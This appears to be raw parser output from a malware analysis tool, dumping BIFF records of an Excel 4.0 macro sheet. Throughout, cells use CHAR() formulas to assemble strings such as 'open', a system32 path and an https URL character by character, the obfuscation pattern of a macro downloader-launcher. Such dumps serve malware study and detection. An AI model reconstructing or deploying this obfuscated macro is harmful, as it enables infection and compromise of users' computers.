                 0006     28 FORMULA : Cell Formula - R33C5 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R33C6 len=13 ptgInt 65 ptgFuncV CHAR (0x006f) ptgInt 34 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C7 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R33C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C1 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C2 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C3 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C4 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C5 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C6 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R34C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R34C8 len=13 ptgInt 74 ptgFuncV CHAR (0x006f) ptgInt 74 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C1 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C2 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C3 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C4 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C5 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R35C8 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C1 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C2 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C3 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C4 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C6 len=6 ptgInt 74 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R36C8 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C1 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C2 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C3 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C4 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C5 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R37C6 len=13 ptgInt 74 ptgFuncV CHAR (0x006f) ptgInt 67 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C7 len=6 ptgInt 112 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R37C8 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C1 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C2 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C3 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C4 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C5 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C6 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R38C8 len=6 ptgInt 74 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C1 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C2 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C3 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C4 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C5 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C6 len=6 ptgInt 74 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R39C7 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R39C8 len=13 ptgInt 74 ptgFuncV CHAR (0x006f) ptgInt 34 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C1 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C2 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C5 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C6 len=6 ptgInt 74 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R40C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C1 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C2 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C5 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C7 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R41C8 len=6 ptgInt 48 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C1 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C2 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C5 len=6 ptgInt 75 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C6 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R42C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C1 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C2 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C5 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C6 len=6 ptgInt 48 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R43C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R44C1 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R44C2 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R44C5 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R44C6 len=13 ptgInt 44 ptgFuncV CHAR (0x006f) ptgInt 34 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R44C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R44C8 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R45C1 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R45C2 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R45C5 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R45C6 len=6 ptgInt 104 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R45C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R45C8 len=13 ptgInt 112 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R46C5 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R46C6 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R46C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R46C8 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R47C5 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R47C6 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R47C7 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R47C8 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R48C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R48C6 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R48C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R48C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R49C5 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R49C6 len=6 ptgInt 112 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R49C7 len=6 ptgInt 112 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R49C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R50C5 len=6 ptgInt 49 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R50C6 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R50C7 len=6 ptgInt 97 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R50C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R51C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R51C6 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R51C7 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R51C8 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R52C5 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R52C6 len=13 ptgInt 58 ptgFuncV CHAR (0x006f) ptgInt 47 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R52C7 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R52C8 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R53C5 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R53C6 len=6 ptgInt 47 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R53C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R53C8 len=13 ptgInt 58 ptgFuncV CHAR (0x006f) ptgInt 92 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R54C5 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R54C6 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R54C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R54C8 len=6 ptgInt 87 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R55C5 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R55C6 len=13 ptgInt 116 ptgFuncV CHAR (0x006f) ptgInt 104 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R55C7 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R55C8 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R56C5 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R56C6 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R56C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R56C8 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R57C5 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R57C6 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R57C7 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R57C8 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R58C5 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R58C6 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R58C7 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R58C8 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R59C5 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R59C6 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R59C7 len=6 ptgInt 121 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R59C8 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R60C5 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R60C6 len=13 ptgInt 110 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R60C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R60C8 len=6 ptgInt 119 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R61C5 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R61C6 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R61C7 len=6 ptgInt 77 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R61C8 len=13 ptgInt 115 ptgFuncV CHAR (0x006f) ptgInt 92 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R62C5 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R62C6 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R62C7 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R62C8 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R63C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R63C6 len=13 ptgInt 97 ptgFuncV CHAR (0x006f) ptgInt 99 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R63C7 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R63C8 len=6 ptgInt 121 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R64C5 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R64C6 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R64C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R64C8 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R65C5 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R65C6 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R65C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R65C8 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R66C5 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R66C6 len=6 ptgInt 120 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R66C7 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R66C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R67C5 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R67C6 len=6 ptgInt 121 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R67C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R67C8 len=6 ptgInt 109 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R68C5 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R68C6 len=6 ptgInt 122 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R68C7 len=6 ptgInt 102 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R68C8 len=13 ptgInt 51 ptgFuncV CHAR (0x006f) ptgInt 50 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R69C5 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R69C6 len=6 ptgInt 47 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R69C7 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R69C8 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R70C5 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R70C6 len=6 ptgInt 102 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R70C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
